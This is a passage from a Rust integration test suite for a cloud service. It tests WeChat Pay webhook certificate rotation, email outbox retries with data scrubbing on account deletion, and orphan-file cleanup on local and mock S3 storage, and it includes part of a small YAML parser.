                    .unwrap()
                    .status()
            }));
        }
        let mut allowed = 0usize;
        let mut limited = 0usize;
        for f in futs {
            match f.await.unwrap() {
                StatusCode::UNAUTHORIZED => allowed += 1,
                StatusCode::TOO_MANY_REQUESTS => limited += 1,
                other => panic!("unexpected status in shared rate limit burst: {other}"),
            }
        }
        assert_eq!(allowed, 4);
        assert_eq!(limited, 4);

        handle_a.abort();
        handle_b.abort();
    }

    #[tokio::test]
    async fn stage3_m3a_wechat_cert_rotation_grace_overlap_and_metrics() {
        use crate::payment_providers::{
            WechatCertStatus, WechatPlatformCertEntry,
            test_keys::{MERCHANT_PKCS8_PRIV, MERCHANT_SPKI_PUB, PLATFORM_PKCS8_PRIV, PLATFORM_SPKI_PUB},
        };

        let dir = TempDir::new("m3a-wx-rot");
        let db = CloudDb::open(&dir.0.join("cloud.sqlite")).unwrap();
        let api_v3_key = "0123456789abcdef0123456789abcdef";
        let now = Utc::now().timestamp();

        let state = CloudState::new(
            db,
            dir.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_allow_mock_checkout_fallback(true)
        .with_wechat_pay_v3_config(
            None,
            Some("1900009999".into()),
            Some("wx9999888877776666".into()),
            Some("MERCH_SER_1".into()),
            Some(api_v3_key.into()),
            Some(MERCHANT_PKCS8_PRIV.into()),
            None,
            None,
        )
        .with_wechat_cert_entries(vec![WechatPlatformCertEntry {
            serial_no: "CERT_A".into(),
            public_key_pem: PLATFORM_SPKI_PUB.into(),
            status: WechatCertStatus::Active,
            effective_at: Some(now - 600),
            expires_at: Some(now + 86_400 * 30),
            grace_until: None,
        }]);

        let (base, handle) = spawn_cloud_with_state(state).await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let (_uid, tok) = register_and_pay(&client, &base, "wxrot@pay.test", false).await;

        let make_order = |c: &reqwest::Client, b: &str, t: &str| {
            let c = c.clone();
            let b = b.to_string();
            let t = t.to_string();
            async move {
                let v: serde_json::Value = c
                    .post(format!("{b}/v1/billing/checkout"))
                    .bearer_auth(&t)
                    .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "wechat_pay" }))
                    .send()
                    .await
                    .unwrap()
                    .json()
                    .await
                    .unwrap();
                v["order_id"].as_str().unwrap().to_string()
            }
        };

        let sign_wechat_with_key = |priv_pem: &str, ord_id: &str, tx_id: &str| {
            let plain = serde_json::to_vec(&serde_json::json!({
                "mchid": "1900009999",
                "appid": "wx9999888877776666",
                "out_trade_no": ord_id,
                "transaction_id": tx_id,
                "trade_state": "SUCCESS",
                "amount": { "total": 10800, "currency": "CNY" }
            }))
            .unwrap();
            let ct = payment_providers::wechat_aead_aes_256_gcm_encrypt(
                api_v3_key,
                "wxrotnc12345",
                "transaction",
                &plain,
            )
            .unwrap();
            let env = serde_json::to_vec(&serde_json::json!({
                "id": format!("EV-WX-{}", Uuid::new_v4().simple()),
                "event_type": "TRANSACTION.SUCCESS",
                "resource_type": "encrypt-resource",
                "resource": {
                    "algorithm": "AEAD_AES_256_GCM",
                    "ciphertext": ct,
                    "associated_data": "transaction",
                    "nonce": "wxrotnc12345"
                }
            }))
            .unwrap();
            let ts_str = now.to_string();
            let hdr_nonce = "hdrnonce1";
            let mut msg = format!("{ts_str}\n{hdr_nonce}\n").into_bytes();
            msg.extend_from_slice(&env);
            msg.push(b'\n');
            let sig = payment_providers::rsa_sha256_sign_b64(priv_pem, &msg).unwrap();
            (env, ts_str, hdr_nonce.to_string(), sig)
        };

        // 1. Unknown serial fails 401; CERT_A succeeds 200
        let ord1 = make_order(&client, &base, &tok).await;
        let (env1, ts1, hn1, sig1) = sign_wechat_with_key(PLATFORM_PKCS8_PRIV, &ord1, "wx_tx_a1");
        let bad_serial = client
            .post(format!("{base}/v1/billing/webhook/wechat_pay"))
            .header("Wechatpay-Timestamp", &ts1)
            .header("Wechatpay-Nonce", &hn1)
            .header("Wechatpay-Signature", &sig1)
            .header("Wechatpay-Serial", "UNKNOWN_SERIAL")
            .header("Content-Type", "application/json")
            .body(env1.clone())
            .send()
            .await
            .unwrap();
        assert_eq!(bad_serial.status(), StatusCode::UNAUTHORIZED);

        let ok_a = client
            .post(format!("{base}/v1/billing/webhook/wechat_pay"))
            .header("Wechatpay-Timestamp", &ts1)
            .header("Wechatpay-Nonce", &hn1)
            .header("Wechatpay-Signature", &sig1)
            .header("Wechatpay-Serial", "CERT_A")
            .header("Content-Type", "application/json")
            .body(env1)
            .send()
            .await
            .unwrap();
        assert_eq!(ok_a.status(), StatusCode::OK);

        // 2. Hot-reload overlap window: CERT_A in Grace (expired expires_at, future grace_until), CERT_B Active (expiring in 2 days)
        let reload_overlap = client
            .post(format!("{base}/v1/admin/billing/wechat-certs/reload"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({
                "certs": [
                    {
                        "serial_no": "CERT_A",
                        "public_key_pem": PLATFORM_SPKI_PUB,
                        "status": "grace",
                        "effective_at": now - 1000,
                        "expires_at": now - 60,
                        "grace_until": now + 3600
                    },
                    {
                        "serial_no": "CERT_B",
                        "public_key_pem": MERCHANT_SPKI_PUB,
                        "status": "active",
                        "effective_at": now - 60,
                        "expires_at": now + 2 * 86_400
                    }
                ]
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(reload_overlap.status(), StatusCode::OK);

        // Both CERT_A (grace) and CERT_B (active) verify 200
        let ord2 = make_order(&client, &base, &tok).await;
        let (env2, ts2, hn2, sig2) = sign_wechat_with_key(PLATFORM_PKCS8_PRIV, &ord2, "wx_tx_a2");
        let ok_grace = client
            .post(format!("{base}/v1/billing/webhook/wechat_pay"))
            .header("Wechatpay-Timestamp", &ts2)
            .header("Wechatpay-Nonce", &hn2)
            .header("Wechatpay-Signature", &sig2)
            .header("Wechatpay-Serial", "CERT_A")
            .header("Content-Type", "application/json")
            .body(env2)
            .send()
            .await
            .unwrap();
        assert_eq!(ok_grace.status(), StatusCode::OK);

        let ord3 = make_order(&client, &base, &tok).await;
        let (env3, ts3, hn3, sig3) = sign_wechat_with_key(MERCHANT_PKCS8_PRIV, &ord3, "wx_tx_b1");
        let ok_b = client
            .post(format!("{base}/v1/billing/webhook/wechat_pay"))
            .header("Wechatpay-Timestamp", &ts3)
            .header("Wechatpay-Nonce", &hn3)
            .header("Wechatpay-Signature", &sig3)
            .header("Wechatpay-Serial", "CERT_B")
            .header("Content-Type", "application/json")
            .body(env3.clone())
            .send()
            .await
            .unwrap();
        assert_eq!(ok_b.status(), StatusCode::OK);

        // 3. Invalid PEM reload fails 400 and atomically preserves previous store
        let bad_reload = client
            .post(format!("{base}/v1/admin/billing/wechat-certs/reload"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({
                "certs": [{
                    "serial_no": "CERT_BROKEN",
                    "public_key_pem": "-----BEGIN PUBLIC KEY-----\nNOT_VALID_DER\n-----END PUBLIC KEY-----"
                }]
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(bad_reload.status(), StatusCode::BAD_REQUEST);

        let list_certs: serde_json::Value = client
            .get(format!("{base}/v1/admin/billing/wechat-certs"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(list_certs["certs"].as_array().unwrap().len(), 2);
        assert_eq!(list_certs["telemetry"]["active_count"], 1);
        assert_eq!(list_certs["telemetry"]["grace_count"], 1);
        assert_eq!(list_certs["telemetry"]["expiring_soon_count"], 1);

        // Check /metrics exposes WeChat cert gauges & counters
        let metrics_text = client
            .get(format!("{base}/metrics"))
            .send()
            .await
            .unwrap()
            .text()
            .await
            .unwrap();
        assert!(metrics_text.contains("wpmmcc_cloud_wechat_platform_certs_active 1"));
        assert!(metrics_text.contains("wpmmcc_cloud_wechat_platform_certs_grace 1"));
        assert!(metrics_text.contains("wpmmcc_cloud_wechat_platform_certs_expiring_soon 1"));
        assert!(metrics_text.contains("wpmmcc_cloud_wechat_cert_reloads_total 1"));
        assert!(metrics_text.contains("wpmmcc_cloud_wechat_cert_unknown_serial_total 1"));
        assert!(metrics_text.contains("wpmmcc_cloud_wechat_platform_cert_min_expiry_seconds "));

        // 4. Retire CERT_A and expire grace on CERT_C -> both rejected 401
        let retire_reload = client
            .post(format!("{base}/v1/admin/billing/wechat-certs/reload"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({
                "certs": [
                    {
                        "serial_no": "CERT_A",
                        "public_key_pem": PLATFORM_SPKI_PUB,
                        "status": "retired"
                    },
                    {
                        "serial_no": "CERT_C",
                        "public_key_pem": PLATFORM_SPKI_PUB,
                        "status": "grace",
                        "expires_at": now - 1000,
                        "grace_until": now - 10
                    },
                    {
                        "serial_no": "CERT_B",
                        "public_key_pem": MERCHANT_SPKI_PUB,
                        "status": "active",
                        "expires_at": now + 30 * 86_400
                    }
                ]
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(retire_reload.status(), StatusCode::OK);

        for rejected_serial in ["CERT_A", "CERT_C"] {
            let ord_rej = make_order(&client, &base, &tok).await;
            let (env_r, ts_r, hn_r, sig_r) =
                sign_wechat_with_key(PLATFORM_PKCS8_PRIV, &ord_rej, "wx_tx_rej");
            let r = client
                .post(format!("{base}/v1/billing/webhook/wechat_pay"))
                .header("Wechatpay-Timestamp", &ts_r)
                .header("Wechatpay-Nonce", &hn_r)
                .header("Wechatpay-Signature", &sig_r)
                .header("Wechatpay-Serial", rejected_serial)
                .header("Content-Type", "application/json")
                .body(env_r)
                .send()
                .await
                .unwrap();
            assert_eq!(r.status(), StatusCode::UNAUTHORIZED);
        }

        handle.abort();
    }

    #[tokio::test]
    async fn stage3_m3a_email_outbox_retries_429_5xx_to_200_idempotency_and_gdpr_scrub() {
        use axum::routing::post as axum_post;
        use std::sync::{
            Mutex,
            atomic::{AtomicUsize, Ordering},
        };

        let call_num = Arc::new(AtomicUsize::new(0));
        let inbox: Arc<Mutex<Vec<serde_json::Value>>> = Arc::new(Mutex::new(Vec::new()));
        let call_ref = call_num.clone();
        let inbox_ref = inbox.clone();

        let mock_mail = Router::new().route(
            "/mail/emails",
            axum_post(move |Json(body): Json<serde_json::Value>| {
                let n = call_ref.fetch_add(1, Ordering::SeqCst) + 1;
                let inbox_store = inbox_ref.clone();
                async move {
                    match n {
                        1 => (
                            StatusCode::TOO_MANY_REQUESTS,
                            [("Retry-After", "0")],
                            Json(serde_json::json!({ "error": "rate_limited" })),
                        )
                            .into_response(),
                        2 => (
                            StatusCode::INTERNAL_SERVER_ERROR,
                            Json(serde_json::json!({ "error": "upstream_500" })),
                        )
                            .into_response(),
                        3 => {
                            inbox_store.lock().unwrap().push(body);
                            (StatusCode::OK, Json(serde_json::json!({ "id": "msg_ok_1" })))
                                .into_response()
                        }
                        _ => (
                            StatusCode::BAD_REQUEST,
                            Json(serde_json::json!({ "error": "permanent_400" })),
                        )
                            .into_response(),
                    }
                }
            }),
        );

        let mail_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let mail_addr = mail_listener.local_addr().unwrap();
        let mail_srv = tokio::spawn(async move {
            let _ = axum::serve(mail_listener, mock_mail).await;
        });

        let dir = TempDir::new("m3a-email-outbox");
        let db = CloudDb::open(&dir.0.join("cloud.sqlite")).unwrap();
        let state = CloudState::new(
            db,
            dir.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_mail_api_config(
            Some(format!("http://{mail_addr}/mail")),
            Some("re_key_outbox".into()),
            Some("noreply@wpmmcc.dev".into()),
        )
        .with_email_retry_base_secs(0)
        .with_email_max_attempts(5)
        .with_expose_dev_tokens(false);
        let state_ref = state.clone();
        let (base, handle) = spawn_cloud_with_state(state).await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (uid, tok) = register_and_pay(&client, &base, "outbox@mail.test", false).await;

        // 1. Attempt #1 hits 429 -> HTTP 200 returned, outbox stays pending (attempt_count=1), inbox empty
        let req_ver = client
            .post(format!("{base}/v1/auth/request-email-verify"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap();
        assert_eq!(req_ver.status(), StatusCode::OK);
        assert!(inbox.lock().unwrap().is_empty());

        let list1: serde_json::Value = client
            .get(format!("{base}/v1/admin/email-outbox"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let items1 = list1["items"].as_array().unwrap();
        assert_eq!(items1.len(), 1);
        assert_eq!(items1[0]["status"], "pending");
        assert_eq!(items1[0]["attempt_count"], 1);
        assert!(
            items1[0].get("html_body").is_none(),
            "admin email-outbox API must omit html_body"
        );
        let idem_key = items1[0]["idempotency_key"].as_str().unwrap().to_string();

        // Duplicate idempotency_key enqueue is a no-op
        let dup = auth::enqueue_email_outbox(
            &state_ref,
            Some(&uid),
            &idem_key,
            "outbox@mail.test",
            "dup",
            "<p>dup</p>",
            "email_verify",
        )
        .await
        .unwrap();
        assert!(dup.is_none());

        // 2. Drain #1 -> hits 500 -> stays pending (attempt_count=2)
        let d1: serde_json::Value = client
            .post(format!("{base}/v1/admin/email-outbox/drain"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(d1["claimed"], 1);
        assert_eq!(d1["retried"], 1);
        assert_eq!(d1["sent"], 0);

        // 3. Drain #2 -> hits 200 -> sent (attempt_count=3) & delivered exact 1 email
        let d2: serde_json::Value = client
            .post(format!("{base}/v1/admin/email-outbox/drain"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(d2["claimed"], 1);
        assert_eq!(d2["sent"], 1);

        let delivered = inbox.lock().unwrap().clone();
        assert_eq!(delivered.len(), 1);
        let emv_re = regex::Regex::new(r"emv_[0-9a-f]{32}").unwrap();
        let token_str = emv_re
            .find(delivered[0]["html"].as_str().unwrap())
            .unwrap()
            .as_str()
            .to_string();
        let ver_ok = client
            .post(format!("{base}/v1/auth/verify-email"))
            .json(&serde_json::json!({ "token": token_str }))
            .send()
            .await
            .unwrap();
        assert_eq!(ver_ok.status(), StatusCode::OK);

        // 4. Call #4 returns permanent 400 -> password_reset_request marks outbox row `failed` immediately
        let pr_req = client
            .post(format!("{base}/v1/auth/password-reset/request"))
            .json(&serde_json::json!({ "email": "outbox@mail.test" }))
            .send()
            .await
            .unwrap();
        assert_eq!(pr_req.status(), StatusCode::OK);

        let failed_list: serde_json::Value = client
            .get(format!("{base}/v1/admin/email-outbox?status=failed"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(failed_list["items"].as_array().unwrap().len(), 1);
        assert_eq!(failed_list["items"][0]["status"], "failed");

        let metrics_txt = client
            .get(format!("{base}/metrics"))
            .send()
            .await
            .unwrap()
            .text()
            .await
            .unwrap();
        assert!(metrics_txt.contains("wpmmcc_cloud_email_outbox_count{status=\"sent\"} 1"));
        assert!(metrics_txt.contains("wpmmcc_cloud_email_outbox_count{status=\"failed\"} 1"));
        assert!(metrics_txt.contains("wpmmcc_cloud_email_sent_total 1"));
        assert!(metrics_txt.contains("wpmmcc_cloud_email_failed_total 1"));

        // 5. Account deletion scrubs email_outbox rows
        let del = client
            .delete(format!("{base}/v1/account"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "password": "password123" }))
            .send()
            .await
            .unwrap();
        assert_eq!(del.status(), StatusCode::OK);

        let after_del: serde_json::Value = client
            .get(format!("{base}/v1/admin/email-outbox"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert!(after_del["items"].as_array().unwrap().is_empty());

        handle.abort();
        mail_srv.abort();
    }

    #[tokio::test]
    async fn stage3_m3a_storage_delete_and_orphan_cleanup_dry_run_default_local_and_mock_s3() {
        use axum::{
            body::Bytes,
            extract::{Path as AxumPath, Query as AxumQuery},
            routing::{get as axum_get, put as axum_put},
        };
        use std::collections::BTreeMap;
        use std::sync::Mutex;

        // --- Part A: LocalDisk ---
        let dir = TempDir::new("m3a-gc-local");
        let db = CloudDb::open(&dir.0.join("cloud.sqlite")).unwrap();
        let storage_dir = dir.0.join("storage");
        let state = CloudState::new(
            db,
            storage_dir.clone(),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_allow_mock_checkout_fallback(true);
        let (base, handle) = spawn_cloud_with_state(state).await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (_uid, tok) = register_and_pay(&client, &base, "gc@local.test", true).await;
        let tpl_bytes = make_spec_tplpkg("web", vec![]);
        let pub_r: serde_json::Value = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "slug": "valid-referenced-tpl",
                "name": "Valid Template",
                "profile": "web",
                "visibility": "free_public",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&tpl_bytes)
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let ref_tpl_id = pub_r["template_id"].as_str().unwrap().to_string();

        // Create explicit orphan inside templates/ (backdated so min_age_secs=3600 applies).
        let orphan_rel = "templates/tpl_orphan_local/ver_orphan.tplpkg";
        let orphan_path = storage_dir.join(orphan_rel);
        fs::create_dir_all(orphan_path.parent().unwrap()).unwrap();
        fs::write(&orphan_path, b"orphan_bytes").unwrap();
        let aged = std::time::SystemTime::now() - std::time::Duration::from_secs(7200);
        // Windows needs write access for FILE_WRITE_ATTRIBUTES (`set_modified`).
        fs::OpenOptions::new()
            .write(true)
            .open(&orphan_path)
            .unwrap()
            .set_modified(aged)
            .unwrap();
        assert!(storage_dir.join("cloud-relay-ed25519.pkcs8").is_file());

        // Reject prefix outside templates/
        let bad_prefix = client
            .post(format!("{base}/v1/admin/storage/orphan-cleanup"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({ "prefix": "cloud-relay", "dry_run": false }))
            .send()
            .await
            .unwrap();
        assert_eq!(bad_prefix.status(), StatusCode::BAD_REQUEST);

        // STAB-05: min_age_secs=0 must fail closed
        let refuse_zero = client
            .post(format!("{base}/v1/admin/storage/orphan-cleanup"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({ "min_age_secs": 0 }))
            .send()
            .await
            .unwrap();
        assert_eq!(refuse_zero.status(), StatusCode::BAD_REQUEST);

        // Default dry_run=true with min_age_secs=3600 lists aged orphan, deletes nothing
        let dry_resp: serde_json::Value = client
            .post(format!("{base}/v1/admin/storage/orphan-cleanup"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({ "min_age_secs": 3600 }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(dry_resp["dry_run"], true);
        assert_eq!(dry_resp["deleted_count"], 0);
        assert_eq!(
            dry_resp["orphan_keys"],
            serde_json::json!([orphan_rel])
        );
        assert!(orphan_path.is_file());

        // Execute with dry_run = false, min_age_secs = 3600
        let exec_resp: serde_json::Value = client
            .post(format!("{base}/v1/admin/storage/orphan-cleanup"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({ "dry_run": false, "min_age_secs": 3600 }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(exec_resp["dry_run"], false);
        assert_eq!(exec_resp["deleted_count"], 1);
        assert_eq!(exec_resp["deleted_keys"], serde_json::json!([orphan_rel]));
        assert!(!orphan_path.exists());
        assert!(storage_dir.join("cloud-relay-ed25519.pkcs8").is_file());

        // Referenced template still acquirable
        let acq = client
            .post(format!("{base}/v1/templates/{ref_tpl_id}/acquire"))
            .send()
            .await
            .unwrap();
        assert_eq!(acq.status(), StatusCode::OK);
        handle.abort();

        // --- Part B: Isolated Mock S3 (PUT, ListObjectsV2, DELETE with SigV4 checks) ---
        let s3_objects: Arc<Mutex<BTreeMap<String, Vec<u8>>>> =
            Arc::new(Mutex::new(BTreeMap::new()));
        s3_objects
            .lock()
            .unwrap()
            .insert("cloud-relay-ed25519.pkcs8".to_string(), b"pkcs8-secret".to_vec());
        s3_objects.lock().unwrap().insert(
            "templates/tpl_s3_orphan/unreferenced.tplpkg".to_string(),
            b"orphan-s3-bytes".to_vec(),
        );
        let deleted_calls: Arc<Mutex<Vec<String>>> = Arc::new(Mutex::new(Vec::new()));

        let s3_store_list = s3_objects.clone();
        let s3_store_put = s3_objects.clone();
        let s3_store_del = s3_objects.clone();
        let del_log = deleted_calls.clone();

        let mock_s3 = Router::new()
            .route(
                "/wpmmcc-tpls",
                axum_get(
                    move |headers: axum::http::HeaderMap,
                          AxumQuery(params): AxumQuery<BTreeMap<String, String>>| {
                        let store = s3_store_list.clone();
                        async move {
                            let auth = headers
                                .get("Authorization")
                                .and_then(|v| v.to_str().ok())
                                .unwrap_or("");
                            assert!(auth.starts_with("AWS4-HMAC-SHA256"));
                            assert_eq!(params.get("list-type").map(String::as_str), Some("2"));
                            let prefix = params.get("prefix").map(String::as_str).unwrap_or("");
                            let guard = store.lock().unwrap();
                            let mut xml = String::from(
                                "<?xml version=\"1.0\" encoding=\"UTF-8\"?><ListBucketResult><IsTruncated>false</IsTruncated>",
                            );
                            for (k, v) in guard.iter() {
                                if k.starts_with(prefix) {
                                    xml.push_str(&format!(
                                        "<Contents><Key>{k}</Key><Size>{}</Size><LastModified>2026-01-01T00:00:00Z</LastModified></Contents>",
                                        v.len()
                                    ));
                                }
                            }
                            xml.push_str("</ListBucketResult>");
                            (
                                StatusCode::OK,
                                [("Content-Type", "application/xml")],
                                xml,
                            )
                        }
                    },
                ),
            )
            .route(
                "/wpmmcc-tpls/{*key}",
                axum_put(
                    move |headers: axum::http::HeaderMap,
                          AxumPath(key): AxumPath<String>,
                          body: Bytes| {
                        let store = s3_store_put.clone();
                        async move {
                            let auth = headers
                                .get("Authorization")
                                .and_then(|v| v.to_str().ok())
                                .unwrap_or("");
                            assert!(auth.starts_with("AWS4-HMAC-SHA256"));
                            store.lock().unwrap().insert(key, body.to_vec());
                            StatusCode::OK
                        }
                    },
                )
                .delete(
                    move |headers: axum::http::HeaderMap, AxumPath(key): AxumPath<String>| {
                        let store = s3_store_del.clone();
                        let log = del_log.clone();
                        async move {
                            let auth = headers
                                .get("Authorization")
                                .and_then(|v| v.to_str().ok())
                                .unwrap_or("");
                            assert!(auth.starts_with("AWS4-HMAC-SHA256"));
                            log.lock().unwrap().push(key.clone());
                            if store.lock().unwrap().remove(&key).is_some() {
                                StatusCode::NO_CONTENT
                            } else {
                                StatusCode::NOT_FOUND
                            }
                        }
                    },
                ),
            );

        let s3_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let s3_addr = s3_listener.local_addr().unwrap();
        let s3_srv = tokio::spawn(async move {
            let _ = axum::serve(s3_listener, mock_s3).await;
        });

        let dir_s3 = TempDir::new("m3a-gc-s3");
        let db_s3 = CloudDb::open(&dir_s3.0.join("cloud.sqlite")).unwrap();
        let s3_store = TemplateObjectStore::s3(storage::S3Config {
            endpoint: format!("http://{s3_addr}"),
            bucket: "wpmmcc-tpls".into(),
            region: "auto".into(),
            access_key: "AKIA_TEST".into(),
            secret_key: "SECRET_TEST".into(),
            public_base_url: None,
        })
        .unwrap();
        let state_s3 = CloudState::with_object_store(
            db_s3,
            dir_s3.0.join("storage"),
            s3_store,
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_allow_mock_checkout_fallback(true);
        let (base_s3, handle_s3) = spawn_cloud_with_state(state_s3).await;

        let (_uid2, tok2) = register_and_pay(&client, &base_s3, "s3gc@s3.test", true).await;
        let pub_s3: serde_json::Value = client
            .post(format!("{base_s3}/v1/templates"))
            .bearer_auth(&tok2)
            .json(&serde_json::json!({
                "slug": "s3-valid-tpl",
                "name": "S3 Valid",
                "profile": "web",
                "visibility": "free_public",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&tpl_bytes)
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(pub_s3["ok"], true);

        // Omitting dry_run defaults to dry_run = true -> 0 DELETE calls
        let s3_dry: serde_json::Value = client
            .post(format!("{base_s3}/v1/admin/storage/orphan-cleanup"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({}))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(s3_dry["dry_run"], true);
        assert_eq!(s3_dry["deleted_count"], 0);
        assert_eq!(
            s3_dry["orphan_keys"],
            serde_json::json!(["templates/tpl_s3_orphan/unreferenced.tplpkg"])
        );
        assert!(deleted_calls.lock().unwrap().is_empty());

        // Execute dry_run = false -> deletes ONLY test orphan, preserves referenced template & pkcs8
        let s3_exec: serde_json::Value = client
            .post(format!("{base_s3}/v1/admin/storage/orphan-cleanup"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({ "dry_run": false }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(s3_exec["dry_run"], false);
        assert_eq!(s3_exec["deleted_count"], 1);
        assert_eq!(
            deleted_calls.lock().unwrap().as_slice(),
            ["templates/tpl_s3_orphan/unreferenced.tplpkg"]
        );
        let remaining_keys: Vec<String> = s3_objects.lock().unwrap().keys().cloned().collect();
        assert!(remaining_keys.contains(&"cloud-relay-ed25519.pkcs8".to_string()));
        assert_eq!(remaining_keys.len(), 2);

        handle_s3.abort();
        s3_srv.abort();
    }

    #[derive(Debug, Clone, PartialEq)]
    enum YamlVal {
        Null,
        Bool(bool),
        Int(i64),
        Str(String),
        Seq(Vec<YamlVal>),
        Map(BTreeMap<String, YamlVal>),
    }

    impl YamlVal {
        fn as_str(&self) -> Option<&str> {
            match self {
                Self::Str(s) => Some(s.as_str()),
                _ => None,
            }
        }

        fn as_seq(&self) -> Option<&[YamlVal]> {
            match self {
                Self::Seq(s) => Some(s.as_slice()),
                _ => None,
            }
        }

        fn as_map(&self) -> Option<&BTreeMap<String, YamlVal>> {
            match self {
                Self::Map(m) => Some(m),
                _ => None,
            }
        }

        fn get(&self, key: &str) -> Option<&YamlVal> {
            self.as_map()?.get(key)
        }
    }

    #[derive(Debug, Clone)]
    struct YamlLine<'a> {
        line_no: usize,
        indent: usize,
        content: &'a str,
    }

    fn strip_yaml_comment(raw: &str) -> &str {
        let bytes = raw.as_bytes();
        let mut in_single = false;
        let mut in_double = false;
        let mut i = 0;
        while i < bytes.len() {
            let b = bytes[i];
            if in_single {
                if b == b'\'' {
                    if i + 1 < bytes.len() && bytes[i + 1] == b'\'' {
                        i += 2;
                        continue;
                    }
                    in_single = false;
                }
            } else if in_double {
                if b == b'\\' {
                    i += 2;
                    continue;
                }
                if b == b'"' {
                    in_double = false;
                }
            } else {
                if b == b'\'' {
                    in_single = true;
                } else if b == b'"' {
                    in_double = true;
                } else if b == b'#' && (i == 0 || bytes[i - 1].is_ascii_whitespace()) {
                    return raw[..i].trim_end();
                }
            }
            i += 1;
        }
        raw.trim_end()
    }

    fn tokenize_yaml_lines(src: &str) -> Result<Vec<YamlLine<'_>>, String> {
        let mut out = Vec::new();
        for (idx, raw_line) in src.lines().enumerate() {
            let line_no = idx + 1;
            let no_cr = raw_line.trim_end_matches('\r');
            if no_cr.starts_with('\t') || no_cr.chars().take_while(|c| *c != '#' && c.is_whitespace()).any(|c| c == '\t') {
                return Err(format!("YAML line {line_no} uses tab indentation"));
            }
            let stripped = strip_yaml_comment(no_cr);
            let indent = stripped.bytes().take_while(|b| *b == b' ').count();
            let content = stripped[indent..].trim();
            if content.is_empty() || content == "---" {
                continue;
            }
            out.push(YamlLine {
                line_no,
                indent,
                content,
            });
        }
        Ok(out)
    }

    fn split_yaml_key_val(content: &str) -> Option<(String, &str)> {
        let bytes = content.as_bytes();
        if bytes.is_empty() || bytes[0] == b'[' || bytes[0] == b'{' {
            return None;
        }
        let mut in_single = false;
        let mut in_double = false;
        let mut i = 0;
        while i < bytes.len() {
            let b = bytes[i];
            if in_single {
                if b == b'\'' {
                    if i + 1 < bytes.len() && bytes[i + 1] == b'\'' {
                        i += 2;
                        continue;
                    }
                    in_single = false;
                }
            } else if in_double {
                if b == b'\\' {
                    i += 2;
                    continue;
                }
                if b == b'"' {
                    in_double = false;
                }
            } else {
                if b == b'\'' && i == 0 {
                    in_single = true;
                } else if b == b'"' && i == 0 {
                    in_double = true;
                } else if b == b':' && (i + 1 == bytes.len() || bytes[i + 1].is_ascii_whitespace()) {
                    let raw_key = content[..i].trim();
                    let val_part = content[i + 1..].trim();
                    let key = unquote_yaml_scalar(raw_key);
                    return Some((key, val_part));
                }
            }
            i += 1;
        }
        None
    }

    fn unquote_yaml_scalar(s: &str) -> String {
        let t = s.trim();
        if t.len() >= 2 && t.starts_with('"') && t.ends_with('"') {
            let inner = &t[1..t.len() - 1];
            let mut out = String::with_capacity(inner.len());
            let mut chars = inner.chars();
            while let Some(ch) = chars.next() {
                if ch == '\\' {
                    match chars.next() {
                        Some('n') => out.push('\n'),
                        Some('t') => out.push('\t'),
                        Some('"') => out.push('"'),
                        Some('\\') => out.push('\\'),
                        Some(other) => {
                            out.push('\\');
                            out.push(other);
                        }
                        None => out.push('\\'),
                    }
                } else {
                    out.push(ch);
                }
            }
            return out;
        }
        if t.len() >= 2 && t.starts_with('\'') && t.ends_with('\'') {
            return t[1..t.len() - 1].replace("''", "'");
        }
        t.to_string()
    }

    fn parse_inline_yaml_val(raw: &str) -> Result<YamlVal, String> {
        let t = raw.trim();
